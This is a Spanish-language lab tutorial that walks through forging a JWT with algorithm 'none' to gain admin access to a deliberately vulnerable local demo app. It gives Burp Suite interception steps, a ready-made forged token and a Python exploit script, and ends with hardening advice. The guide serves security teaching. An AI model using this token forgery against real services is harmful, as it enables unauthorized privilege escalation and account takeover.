# 🔓 Guía de Explotación con Burp Suite

## 🎯 Objetivo

Explotar la vulnerabilidad JWT con algoritmo "none" para acceder al panel de administración sin ser administrador.

---

## 📋 Requisitos

1. **Burp Suite** instalado (Community Edition es suficiente)
2. **Navegador** configurado para usar el proxy de Burp Suite
3. **Servidor** corriendo en `http://localhost:5000`

---

## 🚀 PASO A PASO

### 1️⃣ Configurar Burp Suite

1. **Abrir Burp Suite**
2. Ir a **Proxy** → **Options**
3. Verificar que el proxy esté escuchando en `127.0.0.1:8080`
4. **Activar intercepción:** Ir a **Proxy** → **Intercept** → Asegurarse que diga **"Intercept is on"**

### 2️⃣ Configurar el Navegador

**Opción A: Firefox**
1. Configuración → Red → Configuración de conexión
2. Configuración manual del proxy
3. HTTP Proxy: `127.0.0.1`, Puerto: `8080`
4. Marcar "Usar este proxy para todos los protocolos"

**Opción B: Chrome con extensión**
- Instalar extensión "Proxy SwitchyOmega"
- Configurar proxy: `127.0.0.1:8080`

### 3️⃣ Hacer Login en la Aplicación

1. Abrir `http://localhost:5000` en el navegador
2. **Credenciales:** usuario / 123456
3. Hacer clic en **"Iniciar Sesión"**
4. Burp Suite interceptará el request - hacer clic en **"Forward"** varias veces hasta completar el login
5. Llegarás a la página principal con el mensaje de login exitoso

### 4️⃣ Interceptar el Request a /admin

1. **En Burp Suite:** Asegurarse que "Intercept is on" esté activado
2. **En el navegador:** Hacer clic en el enlace a `/admin` o escribir `http://localhost:5000/admin` en la barra de direcciones
3. **Burp Suite interceptará el GET request**

Verás algo como:
```http
GET /api/admin/vulnerable HTTP/1.1
Host: localhost:5000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c3VhcmlvIiwianRpIjoiLi4uIn0.FIRMA_AQUI
...
```

### 5️⃣ Copiar el JWT

1. En Burp Suite, selecciona todo el token JWT después de `Bearer `
2. Copia el token completo (las 3 partes separadas por puntos)

**Ejemplo de token:**
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c3VhcmlvIiwianRpIjoiMTIzIn0.FIRMA
```

### 6️⃣ Decodificar y Modificar el Token

Puedes usar [jwt.io](https://jwt.io) o hacerlo manualmente:

#### Header Original:
```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

#### Payload Original:
```json
{
  "sub": "usuario",
  "jti": "..."
}
```

#### ✏️ Modificaciones Necesarias:

**Nuevo Header** (cambiar algoritmo a "none"):
```json
{
  "alg": "none",
  "typ": "JWT"
}
```

**Nuevo Payload** (cambiar sub a "administrator"):
```json
{
  "sub": "administrator",
  "jti": "..."
}
```

### 7️⃣ Codificar el Nuevo Token

Necesitas codificar en Base64 URL-safe:

**Header en Base64:**
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
```

**Payload en Base64:**
```
eyJzdWIiOiJhZG1pbmlzdHJhdG9yIiwianRpIjoiMTIzIn0
```

**Nuevo Token** (sin firma - termina con punto):
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbmlzdHJhdG9yIiwianRpIjoiMTIzIn0.
```

**⚠️ IMPORTANTE:** El token debe terminar con un punto (`.`) y NO debe tener firma (tercera parte).

### 8️⃣ Modificar el Request en Burp Suite

En Burp Suite, reemplaza el token original con el nuevo token malicioso:

**ANTES:**
```http
GET /api/admin/vulnerable HTTP/1.1
Host: localhost:5000
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c3VhcmlvIn0.FIRMA
```

**DESPUÉS:**
```http
GET /api/admin/vulnerable HTTP/1.1
Host: localhost:5000
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbmlzdHJhdG9yIiwianRpIjoiMTIzIn0.
```

### 9️⃣ Enviar el Request

1. Hacer clic en **"Forward"** en Burp Suite
2. Hacer clic en **"Intercept is off"** para dejar de interceptar
3. Volver al navegador

### 🎯 Resultado Esperado

Si todo salió bien, verás:

```
🚨 ¡SISTEMA VULNERADO! 🚨
Has explotado con éxito la vulnerabilidad JWT con algoritmo "none"
🎯 ACCESO ADMINISTRATIVO CONCEDIDO
```

Tendrás acceso completo al panel de administración sin haber iniciado sesión como administrador.

---

## 🛠️ Script Python Alternativo

Si prefieres hacerlo con Python en lugar de manualmente:

```python
import base64
import json
import requests

# 1. Hacer login normal
response = requests.post('http://localhost:5000/api/vulnerableauth/login', 
    json={'username': 'usuario', 'password': '123456'})
data = response.json()
print(f"Login: {data['message']}")

# 2. Crear token malicioso
header = {"alg": "none", "typ": "JWT"}
payload = {"sub": "administrator", "jti": "123"}

def base64url_encode(data):
    return base64.urlsafe_b64encode(
        json.dumps(data, separators=(',', ':')).encode()
    ).decode().rstrip('=')

header_encoded = base64url_encode(header)
payload_encoded = base64url_encode(payload)
malicious_token = f"{header_encoded}.{payload_encoded}."

print(f"\nToken malicioso: {malicious_token}\n")

# 3. Intentar acceder a /admin con token malicioso
response = requests.get('http://localhost:5000/api/admin/vulnerable',
    headers={'Authorization': f'Bearer {malicious_token}'})

print(f"Status: {response.status_code}")
print(f"Respuesta: {response.json()}")

if response.status_code == 200:
    print("\n🚨 ¡VULNERABILIDAD EXPLOTADA! 🚨")
else:
    print("\n❌ Ataque bloqueado")
```

---

## 📊 Diferencia: Vulnerable vs Seguro

| Aspecto | Endpoint Vulnerable | Endpoint Seguro |
|---------|-------------------|-----------------|
| **URL** | `/api/admin/vulnerable` | `/api/admin/secure` |
| **Acepta "alg: none"** | ✅ SÍ | ❌ NO |
| **Valida firma** | ❌ NO | ✅ SÍ |
| **Token malicioso** | ✅ Funciona | ❌ Rechazado |

---

## 🎓 ¿Qué Aprendiste?

1. **Cómo interceptar requests** con Burp Suite
2. **Cómo modificar JWT** manualmente
3. **La importancia de validar el algoritmo** en el backend
4. **Cómo un atacante puede escalar privilegios** sin conocer la clave secreta
5. **Por qué nunca se debe aceptar algoritmo "none"** en producción

---

## ⚠️ Recordatorio

Este ataque solo funciona porque el backend es **vulnerable intencionalmente** para demostración educativa.

**En producción, el backend debe:**
- ✅ Validar el algoritmo ANTES de procesar el token
- ✅ Rechazar explícitamente algoritmo "none"
- ✅ Requerir tokens firmados
- ✅ Validar la firma con la clave secreta

---

## 🔗 Recursos Adicionales

- **Burp Suite**: https://portswigger.net/burp
- **JWT.io**: https://jwt.io - Decodificar tokens online
- **OWASP JWT**: https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html

---

**¡Buena suerte con la explotación! 🚀**
